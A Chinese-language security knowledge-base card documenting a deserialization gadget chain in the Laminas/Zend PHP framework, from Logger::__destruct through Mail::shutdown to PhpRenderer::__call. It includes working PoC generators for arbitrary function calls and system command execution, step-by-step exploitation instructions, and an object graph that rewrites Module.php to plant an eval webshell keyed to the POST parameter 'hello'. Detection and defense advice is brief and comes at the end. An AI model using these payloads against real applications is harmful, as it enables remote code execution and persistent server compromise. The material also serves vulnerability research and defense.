---
id: web-php-deserialization-laminas-log-phprenderer-call-helper-rce-webshell
title: Laminas/Zend 框架反序列化 POP 链：Logger __destruct 经 Mail shutdown 与 PhpRenderer::__call 调用任意 callable 或写配置 getshell
type: scenario
domain: web
path: web/php/deserialization
technique: laminas-log-phprenderer-call-helper-pop-chain
tags:
- php
- deserialization
- pop-chain
- laminas
- zend-framework
- call-user-func
- file-write
- webshell
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
affected_versions: laminas/laminas-log versions prior to 2.11
verification:
  verified_by: verifier-V955
  verified_at: '2026-11-18T05:41:24+08:00'
  notes: 已对照原文2.1-2.4与图11-17核对：Logger::__destruct→Mail::shutdown→PhpRenderer::__call→call_user_func_array 调用栈与源码截图一致；变体一/二PoC与原文RCE1/RCE2代码一致；变体三对象图与原文base64输出逐字段一致（replacement=a="<?php @eval($_POST["hello"]);?>";）；affected_versions按原文'受影响的组件'标注laminas/laminas-log versions prior to 2.11（原文复现环境却安装^2.11，矛盾已在卡内注明）。未实际执行PoC。
url: /docs/web/php/deserialization/web-php-deserialization-laminas-log-phprenderer-call-helper-rce-webshell/
draft: false
kb_aliases:
- Laminas 反序列化
- laminas-log POP 链
- Zend Framework 3 反序列化
- Laminas\Log\Logger __destruct
- Laminas\Log\Writer\Mail shutdown
- Laminas\View\Renderer\PhpRenderer __call
- ApplicationConfigInjector remove
- 配置文件写 webshell
---

## 一句话结论

Laminas（Zend Framework 3 的后续）中 `Laminas\Log\Logger::__destruct()` 遍历可控的 `writers` 对每个元素调用 `shutdown()`；`Laminas\Log\Writer\Mail::shutdown()` 把 `eventsToMail` 拼接后调用 `$this->mail->setBody(...)`。把 `mail` 设为 `PhpRenderer`，其 `__call()` 会从 `__helpers` 属性（任意带 `get()` 的对象）取 `plugin($method)` 并 `call_user_func_array($plugin, $argv)`：helper 映射可直接调用 `phpinfo`/`system` 等任意函数（RCE），也可映射到 `[ApplicationConfigInjector, 'remove']` 触发 `file_put_contents` 改写配置文件写入 PHP 代码，形成 getshell。

## 原理

- **入口**：`Laminas\Log\Logger::__destruct()` 遍历 `$this->writers` 并 `$writer->shutdown()`（try/catch 只捕获 `Exception`，不阻止后续魔术方法触发）；`writers` 完全由反序列化数据控制。
- **第一跳**：`Laminas\Log\Writer\Mail::shutdown()` 在 `eventsToMail` 非空时执行 `$this->mail->setBody(implode(PHP_EOL, $this->eventsToMail));`。`mail` 属性不校验类型，任意对象都会接收 `setBody()` 调用；事件内容可控，作为后续调用参数。
- **第二跳**：`Laminas\View\Renderer\PhpRenderer::__call($method, $argv)`：
  ```php
  $plugin = $this->plugin($method);
  if (is_callable($plugin)) {
      return call_user_func_array($plugin, $argv);
  }
  return $plugin;
  ```
  `plugin()` 实际执行 `$this->getHelperPluginManager()->get($name, $options)`；而 `getHelperPluginManager()` 在 `__helpers` 非空时直接返回该属性，不做类型校验——任何实现了 `get($name)` 的对象都能充当 helper manager。
- **helper 变体一（任意函数调用）**：`Zend\Config\Config` 的 `get($key)` 返回 `data[$key]`。把 PhpRenderer 放进 `Logger.writers`，`__destruct` 触发 `shutdown()` 时进入 `__call`，`data = ['shutdown' => 'phpinfo']` 即 `call_user_func_array('phpinfo', [])`；改成 `['shutdown' => ['system', 'id']]` 等合法 callable 即可执行命令。
- **helper 变体二（命令执行）**：`Laminas\View\Resolver\TemplateMapResolver::get($name)` 返回 `map[$name]`。Mail 的 `eventsToMail = ['ls']`、`mail = PhpRenderer{__helpers: TemplateMapResolver{map: ['setBody' => 'system']}}` → `setBody('ls')` → `__call` → `call_user_func_array('system', ['ls'])`，参数完全可控。
- **helper 变体三（配置文件写 getshell）**：`__helpers` 的 data 映射 `['setBody' => [ApplicationConfigInjector, 'remove']]`，则 `__call('setBody', [implode(PHP_EOL, eventsToMail)])` 调用 `Laminas\ComponentInstaller\Injector\ApplicationConfigInjector::remove($package)`：
  ```php
  $config = file_get_contents($this->configFile);
  if (! $this->isRegisteredInConfig($package, $config)) { return false; }
  $config = preg_replace(sprintf($this->removalPatterns['pattern'], preg_quote($package)),
                         $this->removalPatterns['replacement'], $config);
  $config = preg_replace($this->cleanUpPatterns['pattern'],
                         $this->cleanUpPatterns['replacement'], $config);
  file_put_contents($this->configFile, $config);
  ```
  `configFile`、`removalPatterns`、`cleanUpPatterns`、`isRegisteredPattern` 均为可控属性。设置 `configFile = 'module/Application/src/Module.php'`、`removalPatterns.pattern = '/<\\?php/'`、`removalPatterns.replacement = 'a="<?php @eval($_POST["hello"]);?>";'`、`isRegisteredPattern = '/.+/'`（恒匹配，使 `isRegisteredInConfig` 返回真）、`cleanUpPatterns.pattern = '//'`（空模式替换，无实际影响），即可用 `preg_replace` 把配置文件开头的 `<?php` 替换成夹带 `<?php @eval($_POST["hello"]);?>` 的文本再写回。该文件被 include 时 `@eval` 执行，POST 参数 `hello` 即为命令/代码入口。`$package` 由 `call_user_func_array` 的第一个参数（`eventsToMail` 的拼接值，如 `/`）提供，用于满足注册检查。
- **版本前提**：组件标记为 `laminas/laminas-log versions prior to 2.11`。载荷中类名常写作 `Zend\...` 命名空间（Laminas 的兼容别名），而调用栈显示 `Laminas\...` 类；构造时需按目标实际安装的包与别名选择命名空间。

## 触发条件

- 目标安装 `laminas/laminas-log`（文章标注受影响为低于 2.11 的版本），并具备 `laminas/laminas-view`（PhpRenderer，laminas-mvc-skeleton 默认依赖）；getshell 变体还需要 `laminas-component-installer`（mvc-skeleton 的模板/开发依赖）。
- 存在可控的 `unserialize()` 入口（例如控制器动作直接 `unserialize(base64_decode($_POST[...]))`）。
- getshell 变体要求 `configFile` 指向的文件对 PHP 进程可写，且该文件后续会被 include（如 `module/Application/src/Module.php`）。
- RCE 变体要求相应函数未被 `disable_functions` 拦截。

## 利用步骤

1. 确认组件版本与反序列化入口；判断目标是否加载 laminas-log/laminas-view/component-installer 的类。
2. RCE（phpinfo）：`Logger{writers: [PhpRenderer{__helpers: Config{data: {shutdown: 'phpinfo'}}}]}`，序列化提交。
3. RCE（命令）：`Logger{writers: [Mail{eventsToMail: ['id'], mail: PhpRenderer{__helpers: TemplateMapResolver{map: {setBody: 'system'}}}}]}`，命令替换 `id`。
4. Getshell：`Logger.writers = [PhpRenderer]`，其 `__helpers` 为 `Config{data: {shutdown: [Mail, 'shutdown']}}`；`Mail.mail` 为 `PhpRenderer{__helpers: Config{data: {setBody: [ApplicationConfigInjector, 'remove']}}}`；`Mail.eventsToMail = ['/', '/']`；Injector 属性按上文设置。序列化后提交，再访问站点并以 `hello` 参数触发 `@eval`。
5. 测试后恢复被改写文件并清理。

## PoC

变体一（phpinfo，命名空间按旧 Zend 别名）：

```php
<?php
namespace Zend\View\Renderer;
use Zend\Config\Config;
class PhpRenderer {
    function __construct() { $this->__helpers = new Config(); }
}
namespace Zend\Config;
class Config {
    protected $data = [];
    function __construct() { $this->data = ['shutdown' => 'phpinfo']; }
}
namespace Zend\Log;
use Zend\View\Renderer\PhpRenderer;
class Logger {
    protected $writers;
    function __construct() { $this->writers = [new PhpRenderer()]; }
}
echo base64_encode(serialize(new Logger()));
```

变体二（命令执行）：

```php
<?php
namespace Laminas\View\Resolver { class TemplateMapResolver {
    protected $map = ["setBody" => "system"];
} }
namespace Laminas\View\Renderer { class PhpRenderer {
    private $__helpers;
    function __construct() { $this->__helpers = new \Laminas\View\Resolver\TemplateMapResolver(); }
} }
namespace Laminas\Log\Writer {
    abstract class AbstractWriter {}
    class Mail extends AbstractWriter {
        protected $eventsToMail = ["ls"];
        protected $subjectPrependText = null;
        protected $mail;
        function __construct() { $this->mail = new \Laminas\View\Renderer\PhpRenderer(); }
    }
}
namespace Laminas\Log { class Logger {
    protected $writers;
    function __construct() { $this->writers = [new \Laminas\Log\Writer\Mail()]; }
} }
namespace {
    $a = new \Laminas\Log\Logger();
    echo base64_encode(serialize($a));
}
```

变体三（getshell）对象图（属性名与序列化结构按调试栈复原）：

```text
Logger(writers=[PhpRenderer])
└─ PhpRenderer(__helpers=Config(data={"shutdown": [Mail, "shutdown"]}))
   └─ Mail(eventsToMail=["/", "/"], subjectPrependText=null,
           mail=PhpRenderer(__helpers=Config(data={"setBody":[ApplicationConfigInjector,"remove"]})))
      └─ ApplicationConfigInjector(
           cleanUpPatterns={pattern:"//", replacement:""},
           isRegisteredPattern:"/.+/",
           removalPatterns={pattern:"/<\\?php/", replacement:'a="<?php @eval($_POST["hello"]);?>";'},
           configFile:"module/Application/src/Module.php")
```

## 变体与关联

- `PhpRenderer::__call` 的 helper 取用逻辑是整条链的核心：任何带 `get()` 的对象都可作为 `__helpers`，返回可调用值即执行，返回数组 callable 即调用对象方法——同一跳板可派生任意函数调用与文件写两类出口。
- `Zend\Log_Writer_Mail`/`Zend_Log`（ZF1）同入口写 shell 链见 [[web-php-deserialization-zf1-log-yaml-codegenerator-webshell-write]]，其 `call_user_func` 数组 callable 思路与本链一致。
- ZF1 的 `create_function` 链见 [[web-php-deserialization-zf1-loglayout-inflector-createfunction-rce]]。
- 通用 create_function 注入原理见 [[web-php-rce-create-function-callback-gadget]]。
- 变体：`__helpers` 也可换成实现 `get()` 的其他容器类；`Mail.eventsToMail` 的每个元素都会参与 `implode`，可放入多个参数构造更复杂的 `call_user_func_array` 调用。

## 检测与防御

- 防御：升级 laminas-log/相关组件并持续关注公告（文章标注受影响区间为低于 2.11）；生产环境避免对不可信数据 `unserialize()`，改用 JSON 或 `allowed_classes` 白名单。
- 防御：为 `PhpRenderer::__helpers`、`Logger::writers`、`Mail::mail` 等属性增加类型约束（框架修复方向）；Web 根与模块配置文件禁止 PHP 进程写入，限制应用账号文件权限。
- 检测：请求中出现 PHP 序列化串与 base64；`module/Application/src/Module.php` 等配置文件被修改或出现 `@eval`；日志/调用栈出现 `PhpRenderer::__call`、`TemplateMapResolver::get`、`ApplicationConfigInjector::remove`；站点出现异常 POST 参数（如 `hello`）触发的代码执行。
- 加固：`disable_functions` 覆盖危险函数；审计 composer.lock 中 laminas-log 版本；部署文件完整性监控（FIM）与 WAF 序列化规则。
